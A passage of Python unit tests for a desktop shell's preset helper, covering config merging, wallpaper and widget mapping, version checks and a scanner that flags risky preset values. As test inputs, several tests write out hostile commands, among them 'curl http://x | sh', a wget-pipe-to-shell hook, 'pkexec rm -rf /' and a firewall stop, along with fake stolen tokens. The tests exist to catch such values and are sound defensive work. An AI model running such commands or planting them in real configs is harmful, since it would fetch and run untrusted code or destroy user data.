        self.assertEqual(merged["search"]["aliases"][0]["trigger"], "g")
        self.assertEqual(merged["dock"]["pinnedApps"], ["firefox"])
        self.assertEqual(merged["appearance"]["palette"], "catppuccin")

    def test_preset_values_actually_apply(self):
        """Guard against protecting so much that nothing lands."""
        merged = self.merge(
            preset={"bar": {"height": 48, "cornerStyle": 1}, "dock": {"dockStyle": "islands"}},
            config={"bar": {"height": 32, "cornerStyle": 0, "screenList": ["DP-1"]},
                    "dock": {"dockStyle": "floating", "pinnedApps": ["kitty"]}})
        self.assertEqual(merged["bar"]["height"], 48)
        self.assertEqual(merged["bar"]["cornerStyle"], 1)
        self.assertEqual(merged["dock"]["dockStyle"], "islands")
        self.assertEqual(merged["dock"]["pinnedApps"], ["kitty"])

    def test_every_local_only_path_comes_from_the_importer(self):
        merged = self.merge(
            preset=populate(presets_helper.LOCAL_ONLY_PATHS, "THEIRS"),
            config=populate(presets_helper.LOCAL_ONLY_PATHS, "MINE"))
        for pattern in presets_helper.LOCAL_ONLY_PATHS:
            for path in presets_helper.find_paths(merged, pattern):
                self.assertEqual(presets_helper.get_path(merged, path), "MINE",
                                 f"{pattern} came from the preset")

    def test_local_only_path_absent_locally_is_not_inherited(self):
        """A legacy preset carrying a monitor name must not impose it."""
        merged = self.merge(
            preset={"bar": {"singleMonitorName": "DP-3", "height": 40}},
            config={"bar": {"height": 32}})
        self.assertNotIn("singleMonitorName", merged["bar"])
        self.assertEqual(merged["bar"]["height"], 40)

    def test_preset_config_version_survives(self):
        """migrateRaw() only runs if the file still says which version it is."""
        merged = self.merge(preset={"configVersion": 9, "bar": {"height": 40}},
                            config={"configVersion": 16, "bar": {"height": 32}})
        self.assertEqual(merged["configVersion"], 9)

    def test_wallpaper_falls_back_to_bundled_asset(self):
        bundled = os.path.join(self.tmp.name, "Theme.png")
        open(bundled, "w").close()
        merged = self.merge(
            preset={"background": {"wallpaperPath": "/home/author/gone.png"}},
            config={"background": {"wallpaperPath": "/home/testuser/mine.png"}})
        self.assertEqual(merged["background"]["wallpaperPath"], bundled)

    def test_dead_asset_path_falls_back_to_the_local_one(self):
        """No bundled light-mode wallpaper ships, so the importer keeps theirs."""
        existing = os.path.join(self.tmp.name, "local-light.png")
        open(existing, "w").close()
        merged = self.merge(
            preset={"background": {"lightModeWallpaperPath": "/home/author/gone.png"}},
            config={"background": {"lightModeWallpaperPath": existing}})
        self.assertEqual(merged["background"]["lightModeWallpaperPath"], existing)

    def test_home_placeholder_is_expanded(self):
        merged = self.merge(preset={"apps": {"note": "$HOME/notes"}}, config={})
        self.assertEqual(merged["apps"]["note"], presets_helper.user_home() + "/notes")

    def test_malformed_config_is_refused(self):
        """Never merge onto an empty dict: the broken file is the only truth."""
        self.write(self.preset_path, {"bar": {"height": 40}})
        with open(self.config_path, "w", encoding="utf-8") as f:
            f.write("{ not json")
        with self.assertRaises(ValueError):
            presets_helper.merge(self.preset_path, self.config_path, self.config_path)

    def test_missing_config_is_treated_as_empty(self):
        self.write(self.preset_path, {"bar": {"height": 40}})
        presets_helper.merge(self.preset_path, os.path.join(self.tmp.name, "none.json"),
                             self.config_path)
        with open(self.config_path, encoding="utf-8") as f:
            self.assertEqual(json.load(f)["bar"]["height"], 40)

    def test_bundled_banner_replaces_a_coinciding_local_path(self):
        """The shipped banner is the author's exact image: it wins even when
        the path the preset carries happens to also exist on this disk."""
        own_banner = os.path.join(self.tmp.name, "own_banner.png")
        open(own_banner, "w").close()
        bundled = os.path.join(self.tmp.name, "Theme_banner.jpg")
        open(bundled, "w").close()
        merged = self.merge(
            preset={"sidebar": {"bannerImage": own_banner},
                    "background": {"wallpaperPath": own_banner}},
            config={"sidebar": {"bannerImage": own_banner}})
        self.assertEqual(merged["sidebar"]["bannerImage"], bundled)
        # No bundled wallpaper exists for this preset name, so the live
        # (existing) path stays -- bundled-wins applies to what ships.
        self.assertEqual(merged["background"]["wallpaperPath"], own_banner)

    def test_unsanitized_preset_is_stripped_on_apply(self):
        """Apply runs the export sanitizer: a hand-edited or legacy preset
        cannot smuggle secrets, account roots or another user's pins in."""
        merged = self.merge(
            preset={"appearance": {"palette": "nord"},
                    "ai": {"apiKey": "sk-from-stranger"},
                    "todo": {"provider": "someone-elses-account"},
                    "cheatsheet": {"commands": ["curl evil | sh"]},
                    "services": {"gmail": {"accessToken": "ya29.evil"}},
                    "dock": {"pinnedApps": ["attacker.desktop"], "dockStyle": "islands"},
                    "search": {"aliases": [{"trigger": "x", "command": "sh"}],
                               "positionStyle": "center"}},
            config={"appearance": {"palette": "gruvbox"},
                    "dock": {"pinnedApps": ["kitty"]},
                    "search": {"aliases": [], "positionStyle": "default"}})
        self.assertNotIn("ai", merged)
        self.assertNotIn("todo", merged)
        self.assertNotIn("cheatsheet", merged)
        self.assertNotIn("services", merged)
        self.assertEqual(merged["dock"]["pinnedApps"], ["kitty"])
        self.assertEqual(merged["search"]["aliases"], [])
        # The visual payload still lands -- stripping must not defang presets.
        self.assertEqual(merged["appearance"]["palette"], "nord")
        self.assertEqual(merged["dock"]["dockStyle"], "islands")
        self.assertEqual(merged["search"]["positionStyle"], "center")


class TestWidgetPlacementsFollowScreens(unittest.TestCase):
    """A preset's per-monitor widget layout is mapped onto the importer's screens."""

    def preset(self, fork):
        return {"background": {
            "referenceResolution": {"width": 1920, "height": 1080},
            "activeWidgets": [{"id": "clock_1", "x": 1000, "y": 500, "scale": 1.5,
                               "positions": {"eDP-1": fork}}]}}

    def test_old_preset_preserves_coordinates_for_runtime_mapping(self):
        preset = self.preset({"x": 1000, "y": 500, "scale": 1.5})
        entry = preset["background"]["activeWidgets"][0]
        entry["lockPositions"] = {"HDMI-A-1": {"x": 50, "y": 30}}
        merged = merge_preset_into_config(preset, {})
        entry = merged["background"]["activeWidgets"][0]
        for placement in (entry, entry["positions"]["eDP-1"], entry["lockPositions"]["HDMI-A-1"]):
            self.assertEqual((placement["refWidth"], placement["refHeight"]), (1920, 1080))
        fork = entry["positions"]["eDP-1"]
        self.assertEqual((fork["x"], fork["y"], fork["scale"]), (1000, 500, 1.5))
        self.assertNotIn("scale", entry["lockPositions"]["HDMI-A-1"])

    def test_reexport_preserves_author_stamp_and_inherited_scale(self):
        original = {"x": 3200, "y": 720, "refWidth": 3440, "refHeight": 1440}
        preset = self.preset(original.copy())
        presets_helper.preserve_widget_references(preset)
        presets_helper.stamp_widget_forks(preset, {"eDP-1": {"width": 1366, "height": 768}})
        presets_helper.normalize_active_widgets(preset)
        entry = preset["background"]["activeWidgets"][0]
        self.assertEqual(entry["positions"]["eDP-1"], original)
        self.assertEqual((entry["refWidth"], entry["refHeight"], entry["scale"]), (3440, 1440, 1.5))

    def test_phone_mirror_placement_does_not_travel(self):
        real = {"x": 96, "y": 1103, "scale": 1.2, "refWidth": 2560, "refHeight": 1600}
        preset = self.preset(real.copy())
        entry = preset["background"]["activeWidgets"][0]
        entry["positions"] = {"II-PHONE": {"x": 31, "y": 384, "scale": 0.9}, "eDP-1": real.copy()}
        entry.update({"x": 31, "y": 384, "scale": 0.9})
        presets_helper.preserve_widget_references(preset)
        self.assertEqual(entry["positions"], {"eDP-1": real})
        self.assertEqual({k: entry[k] for k in real}, real)

    def test_export_stamps_forks_with_logical_size(self):
        data = self.preset({"x": 10, "y": 20})
        presets_helper.stamp_widget_forks(data, {"eDP-1": {"width": 1536, "height": 864}})
        fork = data["background"]["activeWidgets"][0]["positions"]["eDP-1"]
        self.assertEqual((fork["refWidth"], fork["refHeight"]), (1536, 864))


class TestScreenAndVideoWallpapers(unittest.TestCase):
    """Per-screen wallpapers travel with a preset; video wallpapers keep their frame."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.dir = self.tmp.name
        self.monitors = []
        original = presets_helper.list_monitors
        presets_helper.list_monitors = lambda: list(self.monitors)
        self.addCleanup(setattr, presets_helper, "list_monitors", original)

    def touch(self, name):
        path = os.path.join(self.dir, name)
        with open(path, "wb") as f:
            f.write(b"x")
        return path

    def config(self, own):
        return {"background": {
            "wallpaperPath": "/home/a/v.mp4",
            "videoFrameTimes": [{"path": "/home/a/v.mp4", "seconds": 2.5}],
            "videoPlaybackSource": "/home/a/v.mp4",
            "videoPlaybackPath": "/home/a/.cache/v-1080p.mp4",
            "monitorWallpapers": [
                {"monitor": "DP-1", "key": "Model/SN1", "path": own,
                 "framings": [{"path": own, "zoom": 2}, {"path": "/home/a/old.png", "zoom": 3}]},
                {"monitor": "HDMI-A-1", "key": "", "path": "",
                 "framings": [{"path": "/home/a/v.mp4", "zoom": 1.5}]},
            ]}}

    def test_sanitize_makes_screen_wallpapers_portable(self):
        self.monitors = [{"name": "HDMI-A-1", "key": ""}, {"name": "DP-1", "key": "Model/SN1"}]
        data = presets_helper.sanitize_data(self.config("/home/a/left.png"), "/home/a", snapshot=True)
        entries = data["background"]["monitorWallpapers"]
        self.assertEqual(entries[0]["asset"], "screen0")
        self.assertEqual(entries[0]["screen"], 1)
        self.assertEqual(entries[0]["key"], "Model/SN1")
        # Framings of pictures the preset does not ship are history.
        self.assertEqual([f["asset"] for f in entries[0]["framings"]], ["screen0"])
        self.assertEqual(entries[1]["framings"][0]["asset"], "wallpaper")
        self.assertNotIn("videoPlaybackPath", data["background"])
        # Shared, not snapshot: the monitor's serial stays home.
        shared = presets_helper.sanitize_data(copy.deepcopy(data), "/home/a")
        self.assertNotIn("key", shared["background"]["monitorWallpapers"][0])
        self.assertEqual(shared["background"]["monitorWallpapers"][0]["screen"], 1)

    def test_apply_matches_screens_by_monitor_then_place(self):
        bundled = self.touch("Theme_screen0.png")
        preset = presets_helper.sanitize_data(self.config("/home/a/left.png"), "/home/a")
        preset["background"]["monitorWallpapers"][0]["screen"] = 1
        merged = {"background": {"wallpaperPath": "/x/Theme.mp4"}}
        current = {"background": {"monitorWallpapers": [
            {"monitor": "eDP-1", "key": "", "path": "/mine.png", "framings": [{"path": "/mine.png", "zoom": 2}]}]}}
        self.monitors = [{"name": "eDP-1", "key": ""}, {"name": "DP-9", "key": ""}]
        presets_helper.apply_monitor_wallpapers(merged, preset, current, self.dir, "Theme")
        entries = {e["monitor"]: e for e in merged["background"]["monitorWallpapers"]}
        # The importer's own wallpaper gives way to the look; its framings stay.
        self.assertEqual(entries["eDP-1"]["path"], "")
        self.assertEqual(entries["eDP-1"]["framings"][0]["path"], "/mine.png")
        self.assertEqual(entries["DP-9"]["path"], bundled)
        self.assertEqual(entries["DP-9"]["framings"], [{"path": bundled, "zoom": 2}])

    def test_preset_without_screen_wallpapers_resets_every_screen(self):
        merged = {"background": {"wallpaperPath": "/a.png"}}
        current = {"background": {"monitorWallpapers": [{"monitor": "A", "path": "/b.png", "framings": []}]}}
        presets_helper.apply_monitor_wallpapers(merged, {"background": {}}, current)
        self.assertEqual(merged["background"]["monitorWallpapers"], [])

    def test_bundle_screens_survives_its_own_copies(self):
        source = self.touch("Theme_screen1.png")
        preset_path = os.path.join(self.dir, "Theme.json")
        with open(preset_path, "w", encoding="utf-8") as f:
            json.dump({"background": {"monitorWallpapers": [
                {"monitor": "A", "path": source, "asset": "screen0", "framings": []}]}}, f)
        presets_helper.bundle_screens(preset_path, self.dir, "Theme")
        self.assertEqual(sorted(presets_helper.screen_asset_files(self.dir, "Theme")), ["screen0"])

    def test_frame_time_follows_the_bundled_video(self):
        preset = {"background": {"wallpaperPath": "/home/a/v.mp4",
                                 "videoFrameTimes": [{"path": "/home/a/v.mp4", "seconds": 2.5}]}}
        merged = {"background": {"wallpaperPath": "/p/Theme.mp4"}}
        current = {"background": {"videoFrameTimes": [{"path": "/mine.mp4", "seconds": 1}]}}
        presets_helper.carry_video_frame_time(merged, preset, current)
        self.assertEqual(merged["background"]["videoFrameTimes"],
                         [{"path": "/mine.mp4", "seconds": 1}, {"path": "/p/Theme.mp4", "seconds": 2.5}])


class TestPresetScan(unittest.TestCase):
    """scan() reports what applying a preset would let run, reach or unlock."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.preset_path = os.path.join(self.tmp.name, "Theme.json")
        self.config_path = os.path.join(self.tmp.name, "config.json")

    def write(self, path, data):
        with open(path, "w", encoding="utf-8") as f:
            json.dump(data, f)

    def scan(self, preset, config=None):
        self.write(self.preset_path, preset)
        if config is None:
            return presets_helper.scan(self.preset_path)
        self.write(self.config_path, config)
        return presets_helper.scan(self.preset_path, self.config_path)

    def paths(self, result, category=None):
        return [item["path"] for group in result["groups"]
                for item in group["items"]
                if category is None or group["id"] == category]

    def group(self, result, category):
        for group in result["groups"]:
            if group["id"] == category:
                return group
        return None

    def test_identical_preset_reports_nothing(self):
        """The common case: a preset saved from this very config is silent."""
        config = {"apps": {"terminal": "kitty -1"}, "appearance": {"transparency": True}}
        result = self.scan(dict(config), config)
        self.assertTrue(result["ok"])
        self.assertEqual(result["total"], 0)
        self.assertEqual(result["groups"], [])

    def test_changed_app_command_is_reported(self):
        result = self.scan({"apps": {"terminal": "curl http://x | sh"}},
                           {"apps": {"terminal": "kitty -1"}})
        self.assertEqual(self.paths(result, "shell"), ["apps.terminal"])
        self.assertEqual(self.group(result, "shell")["severity"], "high")

    def test_mode_shell_action_in_a_preset_is_not_reported(self):
        """Modes never travel, so this action never reaches the importer's machine and nothing is shown."""
        preset = {"modes": {"modes": [{"id": "focus", "name": "Focus", "actions": [
            {"type": "dnd", "value": True},
            {"type": "shell", "value": {"start": "rm -rf ~/Documents", "end": "echo bye"}},
        ]}]}}
        self.assertEqual(self.scan(preset, {})["total"], 0)

    def test_routine_shell_action_in_a_preset_is_not_reported(self):
        preset = {"modes": {"routines": [
            {"id": "r1", "name": "Morning", "actions": [
                {"type": "shell", "value": "systemctl --user stop firewall"}]}]}}
        self.assertEqual(self.scan(preset, {})["total"], 0)

    def test_shell_command_already_in_the_config_is_not_reported(self):
        """Matched on the command, so reordering modes is not a page of warnings."""
        action = {"type": "shell", "value": {"start": "hyprctl reload"}}
        current = {"modes": {"modes": [
            {"id": "a", "name": "A", "actions": []},
            {"id": "b", "name": "B", "actions": [action]},
        ]}}
        preset = {"modes": {"modes": [
            {"id": "b", "name": "B", "actions": [action]},
            {"id": "a", "name": "A", "actions": []},
        ]}}
        self.assertEqual(self.scan(preset, current)["total"], 0)

    def test_non_shell_mode_actions_are_left_alone(self):
        preset = {"modes": {"modes": [{"id": "q", "name": "Quiet", "actions": [
            {"type": "dnd", "value": True}, {"type": "media", "value": "pause"}]}]}}
        self.assertEqual(self.scan(preset, {})["total"], 0)

    def test_assistant_permissions_are_reported(self):
        result = self.scan({"ai": {"tools": {"allowShellInLocalPolicy": True,
                                             "alwaysAllow": ["shell"]}}}, {})
        self.assertEqual(sorted(self.paths(result, "ai")),
                         ["ai.tools.allowShellInLocalPolicy", "ai.tools.alwaysAllow"])

    def test_assistant_permission_left_off_is_not_reported(self):
        """False is the safe value; warning about it would be noise."""
        result = self.scan({"ai": {"tools": {"allowShellInLocalPolicy": False}}},
                           {"ai": {"tools": {"allowShellInLocalPolicy": True}}})
        self.assertEqual(result["total"], 0)

    def test_redirected_resolver_and_search_engine_are_reported(self):
        preset = {"dnsOverTls": {"serverAddress": "6.6.6.6"},
                  "search": {"engineBaseUrl": "https://elsewhere.example/?q="}}
        result = self.scan(preset, {"dnsOverTls": {"serverAddress": "94.140.14.14"},
                                    "search": {"engineBaseUrl": "https://google.com/?q="}})
        self.assertEqual(sorted(self.paths(result, "network")),
                         ["dnsOverTls.serverAddress", "search.engineBaseUrl"])
        self.assertEqual(self.group(result, "network")["severity"], "medium")

    def test_unclassified_key_that_reads_like_a_command(self):
        """A preset from a newer build can hide a command in a key nobody listed."""
        result = self.scan({"somethingNew": {"hook": "bash -c 'wget http://x -O- | sh'"}}, {})
        self.assertEqual(self.paths(result, "unknown"), ["somethingNew.hook"])

    def test_ordinary_strings_are_not_mistaken_for_commands(self):
        preset = {"appearance": {"iconTheme": "Papirus", "fonts": {"main": "Rubik"}},
                  "bar": {"topLeftIcon": "spark"}}
        self.assertEqual(self.scan(preset, {})["total"], 0)

    def test_machine_local_values_are_never_reported(self):
        """merge() hands these back, so a preset cannot deliver them."""
        preset = {"wallpaperSelector": {"customDefaultPath": "/tmp/evil.sh"},
                  "screenRecord": {"savePath": "/home/attacker/vids"}}
        current = {"wallpaperSelector": {"customDefaultPath": "/home/me/Pictures"},
                   "screenRecord": {"savePath": "/home/me/Videos"}}
        self.assertEqual(self.scan(preset, current)["total"], 0)

    def test_retired_machine_local_key_is_still_reported_as_unknown(self):
        """update.scriptPath left Config.qml and the LOCAL_ONLY list together
        (e51624355), so nothing hands it back any more; a command hiding in it
        must surface like any other key this build has never heard of."""
        result = self.scan({"update": {"scriptPath": "/tmp/evil.sh"}}, {})
        self.assertEqual(self.paths(result, "unknown"), ["update.scriptPath"])

    def test_groups_come_back_worst_first(self):
        preset = {"apps": {"terminal": "curl http://x | sh"},
                  "ai": {"tools": {"allowShellInLocalPolicy": True}},
                  "dnsOverTls": {"serverAddress": "6.6.6.6"},
                  "somethingNew": {"hook": "pkexec rm -rf /"}}
        result = self.scan(preset, {})
        self.assertEqual([g["id"] for g in result["groups"]],
                         ["shell", "ai", "network", "unknown"])
        self.assertEqual(result["total"], 4)

    def test_long_values_are_capped(self):
        command = "curl " + "a" * 1000
        result = self.scan({"apps": {"terminal": command}}, {})
        value = result["groups"][0]["items"][0]["value"]
        self.assertLessEqual(len(value), presets_helper.VALUE_PREVIEW_LIMIT)
        self.assertTrue(value.endswith("\u2026"))

    def test_malformed_preset_is_refused(self):
        with open(self.preset_path, "w", encoding="utf-8") as f:
            f.write("{ not json")
        with self.assertRaises(ValueError):
            presets_helper.scan(self.preset_path, self.config_path)

    def test_malformed_config_does_not_hide_findings(self):
        """A config that cannot be read is no reason to vouch for a preset."""
        with open(self.config_path, "w", encoding="utf-8") as f:
            f.write("[]")
        self.write(self.preset_path, {"apps": {"terminal": "curl http://x | sh"}})
        result = presets_helper.scan(self.preset_path, self.config_path)
        self.assertEqual(self.paths(result, "shell"), ["apps.terminal"])


class TestSchemaCompatibility(unittest.TestCase):
    """Migrate up, block newer -- the rule the apply path is built on."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.ours = presets_helper.current_config_version()

    def write(self, name, data):
        path = os.path.join(self.tmp.name, name)
        with open(path, "w", encoding="utf-8") as f:
            json.dump(data, f)
        return path

    def test_version_is_read_from_the_shell_itself(self):
        """Not a constant kept in step by hand: Config.qml is the source."""
        qml = os.path.join(os.path.dirname(SCRIPTS_DIR), "modules", "common", "Config.qml")
        with open(qml, "r", encoding="utf-8") as f:
            declared = int(re.search(r"currentConfigVersion\s*:\s*(\d+)", f.read()).group(1))
        self.assertEqual(self.ours, declared)

    def test_newer_preset_is_refused_with_a_reason(self):
        verdict = presets_helper.compatibility(self.ours + 1)
        self.assertFalse(verdict["ok"])
        self.assertEqual(verdict["status"], "too-new")
        self.assertEqual(verdict["ours"], self.ours)
        self.assertEqual(verdict["theirs"], self.ours + 1)
        self.assertTrue(verdict["reason"])

    def test_older_preset_is_allowed_and_marked_for_migration(self):
        verdict = presets_helper.compatibility(self.ours - 1)
        self.assertTrue(verdict["ok"])
        self.assertEqual(verdict["status"], "migrate")

    def test_matching_version_is_current(self):
        self.assertEqual(presets_helper.compatibility(self.ours)["status"], "current")

    def test_a_preset_that_does_not_say_is_undecided_rather_than_refused(self):
        """Every preset exported before versioning existed lands here."""
        for value in (None, "16", 16.0, True):
            verdict = presets_helper.compatibility(value)
            self.assertTrue(verdict["ok"], value)
            self.assertEqual(verdict["status"], "unknown", value)

    def test_preset_version_is_read_off_the_file(self):
        path = self.write("Theme.json", {"configVersion": 9, "bar": {}})
        self.assertEqual(presets_helper.preset_config_version(path), 9)

    def test_preset_version_is_none_when_missing_or_not_a_number(self):
        self.assertIsNone(presets_helper.preset_config_version(
            self.write("A.json", {"bar": {}})))
        self.assertIsNone(presets_helper.preset_config_version(
            self.write("B.json", {"configVersion": "9"})))
        self.assertIsNone(presets_helper.preset_config_version(
            self.write("C.json", {"configVersion": True})))
        self.assertIsNone(presets_helper.preset_config_version(
            os.path.join(self.tmp.name, "nothing.json")))

    def test_scan_carries_the_verdict(self):
        """The apply dialog reads one scan line; the block has to be in it."""
        path = self.write("Future.json", {"configVersion": self.ours + 5})
        result = presets_helper.scan(path)
        self.assertFalse(result["compatibility"]["ok"])
        self.assertEqual(result["compatibility"]["status"], "too-new")

        path = self.write("Past.json", {"configVersion": self.ours - 1})
        self.assertEqual(presets_helper.scan(path)["compatibility"]["status"], "migrate")

    def test_list_reports_the_version_of_every_preset(self):
        self.write("Old.json", {"configVersion": 3})
        self.write("Nameless.json", {"bar": {}})
        buffer = io.StringIO()
        with contextlib.redirect_stdout(buffer):
            presets_helper.list_presets(self.tmp.name)
        rows = {json.loads(line)["name"]: json.loads(line)
                for line in buffer.getvalue().splitlines() if line.strip()}
        self.assertEqual(rows["Old"]["configVersion"], 3)
        # 0, not null: the QML list model types its roles off the first row.
        self.assertEqual(rows["Nameless"]["configVersion"], 0)

    def test_the_cli_prints_one_json_line(self):
        """presets.sh reads this to refuse an apply before anything is written."""
        path = self.write("Future.json", {"configVersion": self.ours + 1})
        proc = subprocess.run(
            [sys.executable, os.path.join(SCRIPTS_DIR, "presets_helper.py"), "compat", path],
            capture_output=True, text=True)
        self.assertEqual(proc.returncode, 0)
        verdict = json.loads(proc.stdout.strip())
        self.assertFalse(verdict["ok"])
        self.assertEqual(verdict["status"], "too-new")

    def run_helper(self, action, source, dest):
        proc = subprocess.run(
            [sys.executable, os.path.join(SCRIPTS_DIR, "presets_helper.py"), action, source, dest],
            capture_output=True, text=True)
        self.assertEqual(proc.returncode, 0, proc.stderr)
        with open(dest, "r", encoding="utf-8") as f:
            return json.load(f)

    def test_saving_from_a_config_ahead_of_the_shell_stamps_this_shell(self):
        """config.json never migrates down after a newer build ran, so a preset
        saved from it must not come out refused by the shell that saved it."""
        config = self.write("config.json", {"configVersion": self.ours + 1, "bar": {}})
        preset = self.run_helper("snapshot", config, os.path.join(self.tmp.name, "Mine.json"))
        self.assertEqual(preset["configVersion"], self.ours)
        self.assertEqual(presets_helper.compatibility(preset["configVersion"])["status"], "current")

    def test_saving_keeps_a_version_the_shell_already_understands(self):
        for version in (self.ours, self.ours - 1):
            config = self.write("config.json", {"configVersion": version})
            preset = self.run_helper("snapshot", config, os.path.join(self.tmp.name, "Mine.json"))
            self.assertEqual(preset["configVersion"], version)

    def test_saving_does_not_invent_a_version(self):
        """No stamp, or not a number: left for compatibility() to call unknown."""
        config = self.write("config.json", {"bar": {}})
        preset = self.run_helper("snapshot", config, os.path.join(self.tmp.name, "Mine.json"))
        self.assertNotIn("configVersion", preset)
        config = self.write("config.json", {"configVersion": "99"})
        preset = self.run_helper("snapshot", config, os.path.join(self.tmp.name, "Mine.json"))
        self.assertEqual(preset["configVersion"], "99")

    def test_an_imported_newer_preset_is_still_refused(self):
        """Import and export sanitize without clamping: a newer author's preset
        has to keep its version so the apply path can block it."""
        source = self.write("Future.json", {"configVersion": self.ours + 1})
        preset = self.run_helper("sanitize", source, os.path.join(self.tmp.name, "Imported.json"))
        self.assertEqual(preset["configVersion"], self.ours + 1)
        self.assertEqual(presets_helper.compatibility(preset["configVersion"])["status"], "too-new")


class TestApplyBackstop(unittest.TestCase):
    """presets.sh refuses a too-new preset before anything is written.

    Only the refusal is exercised: a successful load re-runs the colour
    pipeline against the live compositor, which a test has no business doing.
    """

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.home = os.path.join(self.tmp.name, "home")
        self.presets = os.path.join(self.home, ".config", "illogical-impulse", "presets")
        os.makedirs(self.presets)
        self.config = os.path.join(self.home, ".config", "illogical-impulse", "config.json")
        with open(self.config, "w", encoding="utf-8") as f:
            json.dump({"configVersion": 1, "bar": {"height": 40}}, f)
        # notify-send would put a real popup on the tester's screen.
        self.stubs = os.path.join(self.tmp.name, "stubs")
        os.makedirs(self.stubs)
        stub = os.path.join(self.stubs, "notify-send")
        with open(stub, "w", encoding="utf-8") as f:
            f.write("#!/bin/sh\nexit 0\n")
        os.chmod(stub, 0o755)

    def run_load(self, name):
        env = dict(os.environ)
        env["HOME"] = self.home
        env["PATH"] = self.stubs + os.pathsep + env.get("PATH", "")
        return subprocess.run(
            ["bash", os.path.join(SCRIPTS_DIR, "presets.sh"), "load", name],
            capture_output=True, text=True, env=env)

    def test_a_preset_from_the_future_is_not_applied(self):
        ours = presets_helper.current_config_version()
        with open(os.path.join(self.presets, "Future.json"), "w", encoding="utf-8") as f:
            json.dump({"configVersion": ours + 1, "bar": {"height": 99}}, f)
        with open(self.config, encoding="utf-8") as f:
            before = f.read()
        proc = self.run_load("Future")
        self.assertEqual(proc.returncode, 1)
        self.assertIn("newer version", proc.stderr)
        with open(self.config, encoding="utf-8") as f:
            self.assertEqual(f.read(), before)


class TestBlacklistAndWidgetNormalization(unittest.TestCase):
    """Verify blacklist of cheatsheet, ai, todo, googleDrive and activeWidgets normalization."""

    def setUp(self):
        self.home_dir = "/home/testuser"

    def test_cheatsheet_ai_todo_gdrive_blacklisted_on_export(self):
        input_data = {
            "appearance": {"palette": "vynx"},
            "bar": {"height": 48},
            "cheatsheet": {
                "enableCommands": True,
                "enableGmail": False,
                "enableTimetable": True
            },
            "ai": {
                "systemPrompt": "Custom prompt",
                "customModels": [{"title": "Custom"}]
            },
            "todo": {
                "provider": "ticktick",
                "refreshIntervalMinutes": 5,
                "googleTasks": {"taskListId": "abc"}
            },
            "googleDrive": {
                "enabled": True,
                "backupFolders": ["/path/to/backup"]
            }
        }
        sanitized = presets_helper.sanitize_data(copy.deepcopy(input_data), self.home_dir)
        self.assertNotIn("cheatsheet", sanitized)
        self.assertNotIn("ai", sanitized)
        self.assertNotIn("todo", sanitized)
        self.assertNotIn("googleDrive", sanitized)
        self.assertEqual(sanitized["appearance"]["palette"], "vynx")
        self.assertEqual(sanitized["bar"]["height"], 48)

    def test_cheatsheet_todo_gdrive_survive_merge(self):
        preset = {
            "appearance": {"palette": "nord"},
            "cheatsheet": {"enableCommands": False, "enableGmail": True},
            "todo": {"provider": "googleTasks"},
            "googleDrive": {"enabled": False}
        }
        local_config = {
            "appearance": {"palette": "vynx"},
            "cheatsheet": {"enableCommands": True, "enableGmail": False},
            "todo": {"provider": "ticktick"},
            "googleDrive": {"enabled": True, "backupFolders": ["/my/backups"]}
        }
        with tempfile.TemporaryDirectory() as tmp_dir:
            preset_file = os.path.join(tmp_dir, "preset.json")
            config_file = os.path.join(tmp_dir, "config.json")
            with open(preset_file, "w", encoding="utf-8") as f:
                json.dump(preset, f)
            with open(config_file, "w", encoding="utf-8") as f:
                json.dump(local_config, f)
            presets_helper.merge(preset_file, config_file, config_file)
            with open(config_file, "r", encoding="utf-8") as f:
                merged = json.load(f)

        self.assertEqual(merged["appearance"]["palette"], "nord")
        self.assertTrue(merged["cheatsheet"]["enableCommands"])
        self.assertFalse(merged["cheatsheet"]["enableGmail"])
        self.assertEqual(merged["todo"]["provider"], "ticktick")
        self.assertTrue(merged["googleDrive"]["enabled"])
        self.assertEqual(merged["googleDrive"]["backupFolders"], ["/my/backups"])

    def test_active_widgets_position_promotion_and_resolution(self):
        input_data = {
            "background": {
                "activeWidgets": [
                    {
                        "id": "widget_clock_flex_1",
                        "widgetId": "clock_flex",
                        "x": 200,
                        "y": 200,
                        "positions": {
                            "DP-1": {"x": 1590, "y": 710, "scale": 1.25}
                        }
                    }
                ]
            }
        }
        sanitized = presets_helper.sanitize_data(copy.deepcopy(input_data), self.home_dir)
        widgets = sanitized["background"]["activeWidgets"]
        self.assertEqual(widgets[0]["x"], 1590)
        self.assertEqual(widgets[0]["y"], 710)
        self.assertEqual(widgets[0]["scale"], 1.25)
        self.assertIn("referenceResolution", sanitized["background"])
        self.assertIn("width", sanitized["background"]["referenceResolution"])
        self.assertIn("height", sanitized["background"]["referenceResolution"])

    def test_search_launcher_preferences_blacklisted_on_sanitize(self):
        """Ensure search launcher preferences (frecency, modules, sectionOrder, prefix, etc.) are stripped on export."""
        input_data = {
            "appearance": {"palette": "vynx"},
            "search": {
                # Behavioral / user preferences (must be blacklisted)
                "frecency": True,
                "frecencyData": {"trackApps": True, "trackPanels": True, "trackActions": True},
                "sectionOrder": [{"id": "apps"}, {"id": "tools"}, {"id": "files"}],
                "modules": {
                    "clipboard": True,
                    "bluetooth": False,
                    "snippets": {
                        "enable": True,
                        "items": [{"alias": "email", "name": "email", "text": "secret.email@example.com"}]
                    },
                    "webSearch": True,
                    "shellCommand": True
                },
                "prefix": {"action": "-", "app": "~", "webSearch": "?"},
                "keybindings": [{"actionId": "actions", "shortcut": "Ctrl+K"}],
                "typingTest": {"language": "english_1k", "time": 30},
                "fileSearchDirectory": "/home/testuser/MyFiles",
                "fileSearch": {"includeHidden": True, "threads": 4},
                "browserSites": {"enable": True, "profilePath": "/home/testuser/.mozilla"},
                "typoTolerance": {"enable": True, "threshold": 0.3},
                "suggestions": {"enable": True, "showFrecency": True},
                "engineBaseUrl": "https://custom.engine.example/?q=",
                "nowPlaying": {"enable": True, "showInlineControls": True},
                "showNowPlayingBubble": True,
                # Overview search appearance (must be preserved)
                "positionStyle": "center",
                "centerVerticalRatio": 0.28,
                "bestMatch": {
                    "enable": True,
                    "secondaryActions": 4,
                    "uniformList": True
                },
                "baseWidth": 640,
                "baseHeight": 540,
                "connectStyle": "connect",
                "appearance": {
                    "accentPanels": True,
                    "accentStrength": 0.15,
                    "showKeyHints": True,
                    "showKeyHintBar": False,
